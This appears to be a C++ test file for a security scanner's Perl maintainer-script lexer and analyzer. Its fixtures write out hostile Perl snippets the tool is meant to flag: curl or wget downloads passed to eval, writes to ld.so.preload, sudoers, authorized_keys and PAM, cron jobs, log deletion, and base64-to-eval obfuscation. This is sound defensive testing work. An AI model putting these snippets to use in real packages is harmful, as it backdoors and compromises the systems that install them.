// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Phase 4B: the Perl maintainer script lexer and analyzer, their dispatch
// from analyze_scripts(), the coverage record's analyzer tag and the
// supervisor's checks of it.

#include <algorithm>
#include <map>
#include <optional>
#include <set>
#include <span>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/perl_analyzer.hpp>
#include <packguard/analyzers/perl_lexer.hpp>
#include <packguard/core/sha256.hpp>
#include <packguard/ingestion/magic_bytes.hpp>
#include <packguard/rules/rule_pack.hpp>
#include <packguard/rules/toml_rule_loader.hpp>
#include <packguard/sandbox/backend.hpp>
#include <packguard/sandbox/ipc.hpp>

#include "corpus_builder.hpp"
#include "script_test_support.hpp"
#include "test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
namespace scripts = packguard::corpus::scripts;

namespace {

// --- lexer helpers -------------------------------------------------------------------

struct Lexed {
  std::string source;
  perl::Unit unit;
  std::vector<perl::NestedRegion> nested;
  std::optional<perl::Problem> problem;

  [[nodiscard]] std::vector<std::string> texts() const {
    std::vector<std::string> out;
    for (const perl::Token& t : unit.tokens) {
      out.emplace_back(t.text);
    }
    return out;
  }
  [[nodiscard]] std::vector<perl::TokenKind> kinds() const {
    std::vector<perl::TokenKind> out;
    for (const perl::Token& t : unit.tokens) {
      out.push_back(t.kind);
    }
    return out;
  }
  [[nodiscard]] const perl::Quote& quote(std::size_t n) const {
    std::size_t seen = 0;
    for (const perl::Token& t : unit.tokens) {
      if (t.kind == perl::TokenKind::Quote) {
        if (seen++ == n) {
          return unit.quotes[t.quote];
        }
      }
    }
    FAIL("no quote " << n);
    static perl::Quote none;
    return none;
  }
  [[nodiscard]] std::string nested_text(std::size_t n) const {
    REQUIRE(n < nested.size());
    return source.substr(nested[n].begin, nested[n].end - nested[n].begin);
  }
  [[nodiscard]] std::string body(const perl::Quote& q) const {
    return source.substr(q.body, q.body_end - q.body);
  }
};

Lexed lex(std::string source, perl::Limits limits = {}) {
  Lexed out;
  out.source = std::move(source);
  out.unit.text = out.source;
  out.unit.begin = 0;
  out.unit.end = static_cast<std::uint32_t>(out.source.size());
  std::size_t budget = limits.max_tokens;
  const auto subs = perl::declared_subs(out.source);
  out.problem = perl::lex(out.unit, subs, limits, budget, out.nested);
  return out;
}

std::string literal_of(const perl::Quote& q) {
  std::string out;
  for (const perl::Part& p : q.parts) {
    if (p.literal) {
      out += p.text;
    } else {
      out += "<" + std::string(1, q.interpolations[p.interpolation].sigil) +
             q.interpolations[p.interpolation].name + ">";
    }
  }
  return out;
}

bool problem_mentions(const Lexed& l, std::string_view what) {
  return l.problem.has_value() && l.problem->message.find(what) != std::string::npos;
}

// --- analyzer helpers ------------------------------------------------------------------

struct PerlRun {
  ScriptResult result;
  [[nodiscard]] bool analyzed() const { return result.status == CoverageStatus::Analyzed; }
  [[nodiscard]] bool has(std::string_view rule) const {
    return std::any_of(result.findings.begin(), result.findings.end(),
                       [&](const Finding& f) { return f.rule_id == rule; });
  }
  [[nodiscard]] std::size_t count(std::string_view rule) const {
    return static_cast<std::size_t>(std::count_if(result.findings.begin(), result.findings.end(),
                                                  [&](const Finding& f) { return f.rule_id == rule; }));
  }
  [[nodiscard]] std::optional<Severity> severity(std::string_view rule) const {
    std::optional<Severity> worst;
    for (const Finding& f : result.findings) {
      if (f.rule_id == rule && (!worst || f.severity > *worst)) {
        worst = f.severity;
      }
    }
    return worst;
  }
  [[nodiscard]] const Finding* first(std::string_view rule) const {
    for (const Finding& f : result.findings) {
      if (f.rule_id == rule) {
        return &f;
      }
    }
    return nullptr;
  }
  [[nodiscard]] std::string dump() const {
    std::string out = std::string(result.status == CoverageStatus::Analyzed ? "ANALYZED" : "GAP") +
                      " " + result.detail + "\n";
    for (const Finding& f : result.findings) {
      out += f.rule_id + " " + std::string(to_string(f.severity)) + " line " +
             std::to_string(f.location ? f.location->line : 0) + ": " + f.evidence + "\n";
    }
    return out;
  }
};

struct PerlOptions {
  bool parser{true};
  std::set<std::string> shipped;
  perl::Limits limits;
};

PerlRun analyze_perl(std::string_view source, const PerlOptions& o = {}) {
  ScriptInput input;
  input.source = source;
  input.kind = shell::ScriptKind::DebianMaintainer;
  input.artifact_path = "control/postinst";
  input.digest = test::digest_of(source);
  ScriptAnalysisOptions options;
  options.package_name = "packguard-fixture";
  options.shipped_paths = o.shipped;
  options.perl_limits = o.limits;
  PerlRun run;
  run.result = analyze_perl_text(input, test::default_rules(), options,
                                 o.parser ? &test::bash_parser() : nullptr);
  return run;
}

std::string perl_script(std::string_view body) {
  return "#!/usr/bin/perl\nuse strict;\nuse warnings;\n" + std::string(body);
}

class Blobs final : public BlobSource {
 public:
  std::map<std::uint32_t, std::string> blobs;
  Result<std::uint64_t> size(std::uint32_t index) override {
    const auto it = blobs.find(index);
    if (it == blobs.end()) {
      return fail(ErrorCode::InternalProtocol, "no blob");
    }
    return std::uint64_t{it->second.size()};
  }
  Result<std::string> read(std::uint32_t index, std::uint64_t offset,
                           std::size_t max_bytes) override {
    const auto it = blobs.find(index);
    if (it == blobs.end()) {
      return fail(ErrorCode::InternalProtocol, "no blob");
    }
    return it->second.substr(static_cast<std::size_t>(offset), max_bytes);
  }
};

ingestion::ManifestEntry script_member(ingestion::EntryStream stream, std::string path,
                                       const std::string& content) {
  ingestion::ManifestEntry e;
  e.stream = stream;
  e.type = ingestion::EntryType::Regular;
  e.path = std::move(path);
  e.mode = 0755;
  e.size = content.size();
  e.content = ingestion::classify_content(
      std::as_bytes(std::span<const char>(content.data(), content.size())), content.size());
  e.sha256 = test::digest_of(content);
  e.has_blob = true;
  return e;
}

}  // namespace

// ======================================================================================
// Lexer
// ======================================================================================

TEST_CASE("Perl lexer tokenises variables, numbers, operators and quote-like constructs",
          "[perl][lexer]") {
  const auto l = lex("my $x = ${y} + @z[1] + $#a + $::g + 0x1F + 1_000 + 0o17 + v5.36;\n"
                     "my $s = q{a{b}c} . qq(x$x) . 'it\\'s';\n"
                     "my @w = qw/one two  three/;\n"
                     "print STDERR \"$0 $$ $& ${^GLOBAL_PHASE}\" if $x->{k}[0];\n");
  REQUIRE_FALSE(l.problem.has_value());
  const auto t = l.texts();
  CHECK(std::find(t.begin(), t.end(), "${y}") != t.end());
  CHECK(std::find(t.begin(), t.end(), "$#a") != t.end());
  CHECK(std::find(t.begin(), t.end(), "$::g") != t.end());
  CHECK(std::find(t.begin(), t.end(), "0x1F") != t.end());
  CHECK(std::find(t.begin(), t.end(), "0o17") != t.end());
  CHECK(std::find(t.begin(), t.end(), "v5.36") != t.end());
  CHECK(literal_of(l.quote(0)) == "a{b}c");
  CHECK(l.quote(1).interpolates);
  CHECK(literal_of(l.quote(1)) == "x<$x>");
  CHECK(literal_of(l.quote(2)) == "it's");
  CHECK(l.quote(3).words == std::vector<std::string>{"one", "two", "three"});
  // "$0 $$ $& ${^GLOBAL_PHASE}": four simple interpolations.
  const perl::Quote& s = l.quote(4);
  REQUIRE(s.interpolations.size() == 4);
  CHECK(s.interpolations[0].name == "0");
  CHECK(s.interpolations[1].name == "$");
  CHECK(s.interpolations[3].name == "^GLOBAL_PHASE");
  // Every bracket is matched.
  for (std::size_t i = 0; i < l.unit.tokens.size(); ++i) {
    const perl::Token& tok = l.unit.tokens[i];
    if (tok.kind == perl::TokenKind::Operator &&
        (tok.text == "(" || tok.text == "[" || tok.text == "{")) {
      REQUIRE(tok.match != perl::kNoIndex);
      CHECK(l.unit.tokens[tok.match].match == i);
    }
  }
}

TEST_CASE("Perl lexer separates regular expressions from division", "[perl][lexer]") {
  const auto l = lex("my $a = $b / 2 / $c;\n"
                     "my @p = split /,\\s*/, $s;\n"
                     "if ($s =~ /^x/ && $t !~ m{y}i) { $n = (1 + 2) / 3 }\n"
                     "my @g = grep { /\\.conf$/ } @f;\n"
                     "my $d = $h{k} / 4;\n"
                     "my $e = $v // 'default';\n"
                     "@p = split //, $s;\n"
                     "return /x/ ? 1 : 0;\n");
  REQUIRE_FALSE(l.problem.has_value());
  std::size_t matches = 0;
  std::size_t divisions = 0;
  for (const perl::Token& t : l.unit.tokens) {
    if (t.kind == perl::TokenKind::Quote && l.unit.quotes[t.quote].kind == perl::QuoteKind::Match) {
      ++matches;
    }
    if (t.kind == perl::TokenKind::Operator && t.text == "/") {
      ++divisions;
    }
  }
  CHECK(matches == 6);    // /,\s*/  /^x/  m{y}  /\.conf$/  //  /x/
  CHECK(divisions == 4);  // $b / 2 / $c, (1 + 2) / 3, $h{k} / 4
  const auto t = l.texts();
  CHECK(std::find(t.begin(), t.end(), "//") != t.end());  // defined-or
}

TEST_CASE("Perl lexer keeps quote-like keywords used as hash keys, methods and sub names",
          "[perl][lexer]") {
  const auto l = lex("my %h = (s => 1, y => 2, q => 3, m => 4, tr => 5);\n"
                     "my $v = $h{s} + $h{ y } + $obj->s(1) + $obj->m;\n"
                     "sub q { 1 }\n"
                     "my $size = -s $file;\n"
                     "$x =~ s{a}{b}g; $x =~ tr/a-z/A-Z/; $x =~ y/a/b/;\n");
  REQUIRE_FALSE(l.problem.has_value());
  std::size_t quotes = 0;
  for (const perl::Token& t : l.unit.tokens) {
    quotes += t.kind == perl::TokenKind::Quote ? 1U : 0U;
  }
  CHECK(quotes == 3);  // s{a}{b}g, tr///, y///
  const auto k = l.kinds();
  CHECK(std::count(k.begin(), k.end(), perl::TokenKind::FileTest) == 1);
  const perl::Quote& s = l.quote(0);
  CHECK(s.kind == perl::QuoteKind::Substitute);
  CHECK(s.flags == "g");
  CHECK(l.body(s) == "a");
}

TEST_CASE("Perl lexer reads here-documents in order, including <<~ and print $fh <<EOF",
          "[perl][lexer][heredoc]") {
  const auto l = lex("print <<\"A\" . <<'B';\n"
                     "first $x\n"
                     "A\n"
                     "second $y\n"
                     "B\n"
                     "my $t = <<~EOT;\n"
                     "    indented $z\n"
                     "      deeper\n"
                     "    EOT\n"
                     "print $fh <<EOF;\n"
                     "to handle\n"
                     "EOF\n"
                     "my $c = <<`CMD`;\n"
                     "id\n"
                     "CMD\n"
                     "print \"after\";\n");
  REQUIRE_FALSE(l.problem.has_value());
  CHECK(literal_of(l.quote(0)) == "first <$x>\n");
  CHECK(literal_of(l.quote(1)) == "second $y\n");
  CHECK(l.quote(2).indented);
  CHECK(literal_of(l.quote(2)) == "indented <$z>\n  deeper\n");
  CHECK(literal_of(l.quote(3)) == "to handle\n");
  CHECK(l.quote(4).kind == perl::QuoteKind::HeredocCommand);
  CHECK(literal_of(l.quote(5)) == "after");
  // The bodies are not lexed as code.
  const auto t = l.texts();
  CHECK(std::find(t.begin(), t.end(), "deeper") == t.end());

  CHECK(problem_mentions(lex("print <<EOF;\nno terminator\n"), "unterminated here-document"));
  CHECK(problem_mentions(lex("print <<EOF . \"multi\nline\";\nbody\nEOF\n"), "here-document"));
  CHECK(problem_mentions(lex("my $t = <<~E;\n  a\n b\n  E\n"), "indented"));
}

TEST_CASE("Perl lexer skips POD and stops at __END__", "[perl][lexer]") {
  const auto l = lex("my $a = 1;\n\n=pod\n\nsystem('rm -rf /'); \"unterminated\n\n=cut\n"
                     "my $b = 2;\n__END__\nsystem(\"curl x | sh\");\n");
  REQUIRE_FALSE(l.problem.has_value());
  const auto t = l.texts();
  CHECK(std::find(t.begin(), t.end(), "system") == t.end());
  CHECK(std::find(t.begin(), t.end(), "$b") != t.end());
  REQUIRE(l.unit.data_section.has_value());
  CHECK(l.source.substr(*l.unit.data_section, 7) == "__END__");
  // POD in the middle of a statement is refused.
  CHECK(problem_mentions(lex("my $a =\n=pod\n"), "POD"));
}

TEST_CASE("Perl interpolation yields literal text, variables and nested code regions",
          "[perl][lexer][interpolation]") {
  const auto l = lex(R"(my $s = "a$x{k}b @{[ `id` ]} ${\ join(',', @l)} $h->[1] $ENV{HOME} \$no @ $";
my $r = qr/^$v(\d|$)/;
s/(\w+)/uc($1)/e;
)");
  REQUIRE_FALSE(l.problem.has_value());
  const perl::Quote& s = l.quote(0);
  REQUIRE(s.interpolations.size() == 5);
  CHECK(s.interpolations[0].name == "x");
  CHECK(s.interpolations[0].element);
  CHECK_FALSE(s.interpolations[0].simple);
  CHECK(s.interpolations[1].name.empty());  // @{[ ... ]}
  CHECK(s.interpolations[4].env_key == std::optional<std::string>("HOME"));
  // Literal parts keep escaped sigils and lone '@' / '$'.
  std::string literal;
  for (const perl::Part& p : s.parts) {
    if (p.literal) {
      literal += p.text;
    }
  }
  CHECK(literal.find("$no @ $") != std::string::npos);
  // Code regions: k, [ `id` ], \ join(...), 1, HOME, then the regex and s///e.
  std::vector<std::string> regions;
  for (std::size_t i = 0; i < l.nested.size(); ++i) {
    regions.push_back(l.nested_text(i));
  }
  CHECK(std::find(regions.begin(), regions.end(), "[ `id` ]") != regions.end());
  CHECK(std::find(regions.begin(), regions.end(), "\\ join(',', @l)") != regions.end());
  CHECK(std::find(regions.begin(), regions.end(), "uc($1)") != regions.end());
  // The pattern interpolates $v but not the $) anchor.
  const perl::Quote& r = l.quote(1);
  REQUIRE(r.interpolations.size() == 1);
  CHECK(r.interpolations[0].name == "v");
  const perl::Quote& e = l.quote(2);
  CHECK(e.eval_count == 1);
}

TEST_CASE("Perl escape decoding", "[perl][lexer]") {
  bool unknown = false;
  CHECK(perl::decode_double_escapes("a\\tb\\n\\x41\\x{263A}\\101\\e\\cA\\N{U+42}\\$", unknown) ==
        "a\tb\nA\xE2\x98\xBA" "A\x1b\x01" "B$");
  CHECK_FALSE(unknown);
  CHECK(perl::decode_double_escapes("\\N{LATIN SMALL LETTER A}", unknown) == "?");
  CHECK(unknown);
  CHECK(perl::decode_single_escapes("it\\'s a \\\\ and \\n", '\'', '\'') == "it's a \\ and \\n");
  CHECK(perl::decode_single_escapes("a\\}b", '{', '}') == "a}b");
  // Unterminated \x{ stays bounded.
  bool u2 = false;
  const std::string many(10000, 'x');
  CHECK(perl::decode_double_escapes("\\x{" + many, u2).size() > 0);
  CHECK(u2);
}

TEST_CASE("Perl lexer refuses ambiguous or unsupported syntax", "[perl][lexer][failclosed]") {
  CHECK(problem_mentions(lex("my $s = \"unterminated;\n"), "unterminated string"));
  CHECK(problem_mentions(lex("if ($x =~ /abc) {}\n"), "unterminated regular expression"));
  CHECK(problem_mentions(lex("my @a = (1, 2;\n"), "unbalanced"));
  CHECK(problem_mentions(lex("my $a = 1; }\n"), "unbalanced"));
  CHECK(problem_mentions(lex("my $caf\xC3\xA9 = 1;\n"), "non-ASCII"));
  CHECK_FALSE(lex("my $s = 'caf\xC3\xA9'; # na\xC3\xAFve\n").problem.has_value());
  CHECK(problem_mentions(lex("my $a = 1;\x01\n"), "control character"));
  CHECK(problem_mentions(lex("my $x = 1;\nif ($y) { ?pat? }\n"), "?PATTERN?"));
  CHECK(problem_mentions(lex("format STDOUT =\n@<<<\n$x\n.\n"), "format"));
  CHECK(problem_mentions(lex("my $s = q xabcx;\n"), "delimiter"));
  CHECK(problem_mentions(lex("my $s = q #abc#;\n"), "delimiter"));
  CHECK(problem_mentions(lex("$x =~ /a(?{ system('id') })b/;\n"), "code block"));
  CHECK(problem_mentions(lex("$x =~ m'(??{ $y })';\n"), "code block"));
  CHECK(problem_mentions(lex("my $x = \"${ unterminated\";\n"), "unterminated ${"));
  CHECK(problem_mentions(lex("print <<  EOF;\nx\nEOF\n"), "here-document"));
}

TEST_CASE("Perl lexer limits: token budget and bracket depth", "[perl][lexer][limits]") {
  perl::Limits small;
  small.max_tokens = 50;
  std::string many;
  for (int i = 0; i < 100; ++i) {
    many += "$x;";
  }
  CHECK(problem_mentions(lex(many, small), "tokens"));
  perl::Limits shallow;
  shallow.max_depth = 16;
  CHECK(problem_mentions(lex(std::string(17, '(') + "1" + std::string(17, ')'), shallow),
                         "nested deeper"));
  CHECK_FALSE(lex(std::string(16, '(') + "1" + std::string(16, ')'), shallow).problem.has_value());
}

TEST_CASE("declared_subs finds sub names", "[perl][lexer]") {
  const auto subs = perl::declared_subs("sub foo { }\nsub Pkg::bar($) {}\nmy $x = \"sub baz\";\n"
                                        "unsub x; subs y;\n");
  CHECK(subs.count("foo") == 1);
  CHECK(subs.at("foo") == 0);
  CHECK(subs.count("bar") == 1);
  CHECK(subs.count("baz") == 1);  // strings too: the set only steers the '/' heuristics
  CHECK(subs.count("x") == 0);
  CHECK(subs.count("y") == 0);
}

// ======================================================================================
// Analyzer
// ======================================================================================

TEST_CASE("Perl scripts are recognised by their #! line", "[perl]") {
  CHECK(is_perl_script("#!/usr/bin/perl\n"));
  CHECK(is_perl_script("#!/usr/bin/perl -w\n"));
  CHECK(is_perl_script("#! /usr/bin/env perl\n"));
  CHECK(is_perl_script("#!/usr/bin/perl5.36.0\n"));
  CHECK(is_perl_script("#!/opt/perl/bin/perl\n"));  // recognised; the path is judged later
  CHECK_FALSE(is_perl_script("#!/bin/sh\nperl -e 1\n"));
  CHECK_FALSE(is_perl_script("#!/usr/bin/python3\n"));
  CHECK_FALSE(is_perl_script("use strict;\n"));
  CHECK_FALSE(is_perl_script("#!/usr/bin/perlish\n"));
}

TEST_CASE("The #! line must name the distribution's perl with static switches", "[perl]") {
  for (const char* ok : {"#!/usr/bin/perl\n", "#!/usr/bin/perl -w\n", "#!/usr/bin/perl -wT\n",
                         "#!/bin/perl -l -0777\n", "#!/usr/bin/env perl\n",
                         "#!/usr/bin/env -S perl -w\n", "#!/usr/bin/perl5.36 -CSD\n"}) {
    INFO(ok);
    CHECK(analyze_perl(std::string(ok) + "print 1;\n").analyzed());
  }
  for (const char* bad : {"#!/opt/perl/bin/perl\n", "#!perl\n", "#!/usr/bin/perl -x\n",
                          "#!/usr/bin/perl -d\n", "#!/usr/bin/perl -e1\n", "#!/usr/bin/perl -q\n",
                          "#!/usr/bin/env PERL5OPT=-d perl\n", "#!/usr/bin/perl script\n"}) {
    INFO(bad);
    const auto r = analyze_perl(std::string(bad) + "print 1;\n");
    CHECK_FALSE(r.analyzed());
    CHECK(r.result.detail.starts_with("perl script not verifiable: "));
  }
  // -M is a `use`, -I a `use lib`.
  CHECK(analyze_perl("#!/usr/bin/perl -MIO::Socket::INET\nprint 1;\n").has(kRulePerlNetwork));
  CHECK(analyze_perl("#!/usr/bin/perl -I/tmp/lib\nprint 1;\n").has(kRulePerlDynamicCode));
  CHECK(analyze_perl("#!/usr/bin/perl -Mstrict\nprint 1;\n").analyzed());
}

TEST_CASE("Benign Debian Perl debconf scripts produce no findings", "[perl][calibration]") {
  for (const std::string& script : {scripts::perl_debconf_config(), scripts::perl_benign_postinst()}) {
    const auto r = analyze_perl(script);
    INFO(r.dump());
    CHECK(r.analyzed());
    CHECK(r.result.findings.empty());
  }
  // The debconf idioms on their own, the way installdeb-wordlist and
  // dictionaries-common generate them.
  const auto idioms = analyze_perl(R"(#!/usr/bin/perl -w
use strict;
use warnings;
use Debconf::Client::ConfModule q(:all);
version ('2.0');
my $capb = capb('backup');
if ( -l "/etc/dictionary" ) {
  input ("medium","dictionaries-common/old_wordlist_link");
}
unregister("shared/packages-wordlist");
my ($errorcode, $oldvalue) = get("shared/question");
$oldvalue = "unset" unless $oldvalue;
if ( $errorcode or $oldvalue eq "unset" ) {
  set("shared/question", "value");
  fset("shared/question", "seen", "false");
}
my @choices = split(/\s*,\s*/, metaget("shared/question", "choices-c"));
my $choices = join(', ', sort { lc($a) cmp lc($b) } @choices);
subst("shared/question", "choices", $choices);
title("Configuration");
beginblock(); input("high", "a/b"); endblock();
my @ret = go();
purge() if $ret[0] == 30;
stop();
1;
)");
  INFO(idioms.dump());
  CHECK(idioms.analyzed());
  CHECK(idioms.result.findings.empty());
}

TEST_CASE("Network modules and sockets are reported; with eval they are critical",
          "[perl][network]") {
  const auto backdoor = analyze_perl(scripts::perl_socket_postinst());
  INFO(backdoor.dump());
  CHECK(backdoor.analyzed());
  CHECK(backdoor.severity(kRulePerlNetwork) == Severity::Critical);
  CHECK(backdoor.severity(kRulePerlDynamicCode) == Severity::Critical);
  CHECK(backdoor.first(kRulePerlDynamicCode)->location->line == 14);

  for (const char* body : {"use LWP::Simple;\nmy $p = get('http://x');\n",
                           "use HTTP::Tiny;\nHTTP::Tiny->new->get('http://x');\n",
                           "require Net::HTTP;\n", "use Socket;\n",
                           "socket(my $s, 2, 1, 6) or die;\n",
                           "my $h = gethostbyname('example.org');\n",
                           "use parent 'IO::Socket::INET';\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    CHECK(r.severity(kRulePerlNetwork) == Severity::High);
  }
  CHECK_FALSE(analyze_perl(perl_script("use IO::Socket::UNIX;\n")).has(kRulePerlNetwork));
  CHECK_FALSE(analyze_perl(perl_script("my %h = (socket => 1);\nmy $v = $h{socket};\n"))
                  .has(kRulePerlNetwork));
  // Downloads through a command plus computed code: the eval is critical too.
  const auto fetch = analyze_perl(perl_script("my $c = `curl -s http://198.51.100.2/x`;\neval $c;\n"));
  CHECK(fetch.severity("AST-NET-001") == Severity::High);
  CHECK(fetch.severity(kRulePerlDynamicCode) == Severity::Critical);
}

TEST_CASE("Writes to persistence paths are judged by the shared rule pack",
          "[perl][persistence]") {
  const auto preload = analyze_perl(scripts::perl_preload_postinst());
  INFO(preload.dump());
  CHECK(preload.analyzed());
  REQUIRE(preload.has("AST-PERSIST-001"));
  CHECK(preload.severity("AST-PERSIST-001") == Severity::Critical);
  CHECK(preload.first("AST-PERSIST-001")->location->line == 8);
  CHECK(preload.first("AST-PERSIST-001")->evidence.find("libpgfix.so") != std::string::npos);

  const std::vector<std::pair<std::string, std::string>> cases = {
      {"open(F, \">>/etc/ld.so.preload\") or die;\nprint F \"/tmp/x.so\\n\";\n",
       "AST-PERSIST-001"},
      {"use Fcntl;\nsysopen(my $s, '/etc/sudoers.d/zz', O_WRONLY|O_CREAT) or die;\n",
       "AST-SEC-001"},
      {"open(my $k, '>>', \"$ENV{HOME}/.ssh/authorized_keys\") or die;\n", "AST-PERSIST-009"},
      {"my $home = $ENV{HOME};\nopen(my $k, '>>', \"$home/.ssh/authorized_keys\");\n",
       "AST-PERSIST-009"},
      {"use File::Copy;\ncopy('/usr/share/x/job', '/etc/cron.d/x') or die;\n",
       "AST-PERSIST-003"},
      {"open(PAM, '>', '/etc/pam.d/common-auth');\nprint PAM \"auth sufficient pam_permit.so\\n\";\n",
       "AST-PERSIST-006"},
      {"symlink('/usr/lib/x/evil.so', '/etc/ld.so.preload');\n", "AST-PERSIST-001"},
      {"rename('/tmp/x', '/etc/sudoers.d/90-x');\n", "AST-SEC-001"},
      {"use File::Slurp;\nwrite_file('/etc/cron.daily/x', \"#!/bin/sh\\nid\\n\");\n",
       "AST-PERSIST-003"},
      {"use Path::Tiny;\npath('/etc/sudoers.d', 'x')->spew(\"ALL ALL=(ALL) NOPASSWD: ALL\\n\");\n",
       "AST-SEC-001"},
      {"use IO::File;\nmy $fh = IO::File->new('/etc/ld.so.preload', 'w');\n", "AST-PERSIST-001"},
      {"use constant PRELOAD => '/etc/ld.so.preload';\nopen(my $f, '>', PRELOAD);\n",
       "AST-PERSIST-001"},
      {"my $d = '/etc/' . 'ld.so' . '.preload';\nopen(my $f, '>', $d);\n", "AST-PERSIST-001"},
      {"my($p) = '/etc/ld.so.preload';\nif (-e $p) { open(F, \"> $p\") || die \"$p\"; }\n",
       "AST-PERSIST-001"},
      {"chmod 04755, '/usr/bin/packguard-tool';\n", "AST-SEC-013"},
      {"unlink '/var/log/auth.log';\n", "AST-SEC-016"},
      {"open(my $u, '>', '/etc/udev/rules.d/99-x.rules');\n"
       "print $u 'ACTION==\"add\", RUN+=\"/usr/bin/x\"', \"\\n\";\n",
       "AST-PERSIST-004"},
  };
  for (const auto& [body, rule] : cases) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.analyzed());
    CHECK(r.has(rule));
    for (const Finding& f : r.result.findings) {
      CHECK(f.category == Category::Script);
      CHECK(f.evidence.starts_with("perl "));
    }
  }
  // Reads and the package's own files are not reported.
  const auto reads = analyze_perl(perl_script("open(my $r, '<', '/etc/sudoers') or die;\n"
                                       "open(R, '/etc/ld.so.preload');\n"
                                       "open(my $w, '>', '/etc/packguard-fixture/x.conf');\n"
                                       "print $w \"key = 1\\n\";\n"));
  INFO(reads.dump());
  CHECK(reads.analyzed());
  CHECK(reads.result.findings.empty());
}

TEST_CASE("Commands are analysed as shell; computed programs are reported", "[perl][commands]") {
  const auto curl = analyze_perl(scripts::perl_curl_postinst());
  INFO(curl.dump());
  CHECK(curl.severity("AST-NET-001") == Severity::Critical);
  CHECK(curl.first("AST-NET-001")->location->line == 4);

  for (const char* body : {"my $o = `wget -q -O- http://198.51.100.2/p`;\n",
                           "my $o = qx{curl http://198.51.100.2/p};\n",
                           "my $o = readpipe('curl http://198.51.100.2/p');\n",
                           "exec('wget', 'http://198.51.100.2/p');\n",
                           "open(my $p, '-|', 'curl', '-s', 'http://198.51.100.2/p') or die;\n",
                           "open(P, \"curl -s http://198.51.100.2/p |\") or die;\n",
                           "use IPC::Open3;\nopen3(my $i, my $o, undef, 'wget', 'http://x/y');\n",
                           "my $o = <<`CMD`;\ncurl http://198.51.100.2/p\nCMD\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.has("AST-NET-001"));
    CHECK_FALSE(r.has(kRulePerlCommand));
  }
  // Static programs with computed arguments are fine; computed programs are not.
  const auto fine = analyze_perl(
      perl_script("my $pkg = shift;\nsystem('dpkg-trigger', $pkg);\nsystem(\"ldconfig\");\n"
           "my $tool = '/usr/sbin/update-foo';\nsystem($tool, '--quiet') == 0 or die;\n"));
  INFO(fine.dump());
  CHECK(fine.analyzed());
  CHECK(fine.result.findings.empty());
  for (const char* body : {"system($ENV{CMD});\n", "my @c = @ARGV;\nsystem(@c);\n",
                           "exec { $prog } 'name', '-x';\n", "my $x = `$cmd --flag`;\n",
                           "system(\"$tool --version\");\n", "open(P, \"$cmd |\");\n",
                           "syscall(59, 0, 0, 0);\n", "my $r = \\&CORE::system;\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK(r.severity(kRulePerlCommand) == Severity::High);
  }
  // A constant that is modified (or aliased by a sub call) is not a constant.
  const auto aliased = analyze_perl(
      perl_script("my $tool = '/usr/bin/true';\nfix($tool);\nsystem($tool);\nsub fix { $_[0] = 'x' }\n"));
  CHECK(aliased.has(kRulePerlCommand));
  const auto reassigned =
      analyze_perl(perl_script("my $tool = '/usr/bin/true';\n$tool = <STDIN>;\nsystem($tool);\n"));
  CHECK(reassigned.has(kRulePerlCommand));
  const auto looped =
      analyze_perl(perl_script("my $tool = 'true';\nfor my $t ($tool) { $t = 'x' }\nsystem($tool);\n"));
  CHECK(looped.has(kRulePerlCommand));
  // Two-argument open of a computed name is a low note.
  const auto two = analyze_perl(perl_script("open(F, $file) or die;\n"));
  CHECK(two.severity(kRulePerlCommand) == Severity::Low);
  CHECK(analyze_perl(perl_script("open(my $f, $mode, $path);\n")).severity(kRulePerlCommand) ==
        Severity::Medium);
}

TEST_CASE("Data piped into interpreters is analysed as nested shell code", "[perl][commands]") {
  const auto piped = analyze_perl(perl_script("open(my $sh, '|-', 'sh') or die;\n"
                                       "print $sh \"echo x > /etc/cron.d/evil\\n\";\n"
                                       "close $sh;\n"));
  INFO(piped.dump());
  CHECK(piped.analyzed());
  CHECK(piped.has("AST-PERSIST-003"));
  CHECK(piped.first("AST-PERSIST-003")->location->line == 4);
  const auto computed = analyze_perl(perl_script("open(SH, '| /bin/bash') or die;\nprint SH $payload;\n"));
  CHECK(computed.has("AST-OBF-002"));
  const auto unseen = analyze_perl(perl_script("open(my $sh, '|-', 'sh') or die;\nsend_to($sh);\n"));
  CHECK(unseen.severity(kRulePerlCommand) == Severity::High);
  // Pipes into ordinary programs are commands like any other.
  const auto mail = analyze_perl(perl_script("open(M, '| /usr/sbin/sendmail -t') or die;\nprint M \"x\";\n"));
  CHECK(mail.result.findings.empty());
}

TEST_CASE("Decode-to-exec fails closed with PERL-OBF-001", "[perl][obfuscation][failclosed]") {
  const auto packed = analyze_perl(scripts::perl_postinst());
  CHECK_FALSE(packed.analyzed());
  CHECK(packed.severity(kRulePerlDecodeExec) == Severity::Critical);
  CHECK(packed.result.detail.find("perl") != std::string::npos);
  for (const char* body :
       {"use MIME::Base64;\nmy $c = decode_base64('c3lzdGVtKCJpZCIp');\neval $c;\n",
        "my $x = unpack('u', $blob);\nmy $y = $x;\neval $y;\n",
        "(my $c = 'flfgrz(\"vq\")') =~ tr/a-z/n-za-m/;\neval $c;\n",
        "my $c = 'flfgrz'; $c =~ tr/a-z/n-za-m/; eval $c;\n",
        "eval join('', map { chr } (115, 121, 115));\n",
        "eval scalar reverse ';)\"di\"(metsys';\n",
        "use MIME::Base64;\nsystem(decode_base64($cmd));\n",
        "use MIME::Base64;\nsystem('sh', '-c', decode_base64($cmd));\n",
        "use MIME::Base64;\nopen(my $sh, '|-', 'sh');\nprint $sh decode_base64($b);\n",
        "s/x/pack('H*', $y)/ee;\n",
        "use Compress::Zlib;\neval uncompress($data);\n"}) {
    INFO(body);
    const auto r = analyze_perl(perl_script(body));
    INFO(r.dump());
    CHECK_FALSE(r.analyzed());
    CHECK(r.severity(kRulePerlDecodeExec) == Severity::Critical);
  }
  // Decoders that never reach an executor are ordinary code.
  const auto benign = analyze_perl(
      perl_script("use MIME::Base64;\nmy $png = decode_base64($icon);\nopen(my $f, '>', $path);\n"
           "print $f $png;\nmy $n = pack('N', 42);\nsystem('printf', '%s', chr(10));\n"));
  INFO(benign.dump());
  CHECK(benign.analyzed());
  CHECK_FALSE(benign.has(kRulePerlDecodeExec));
}

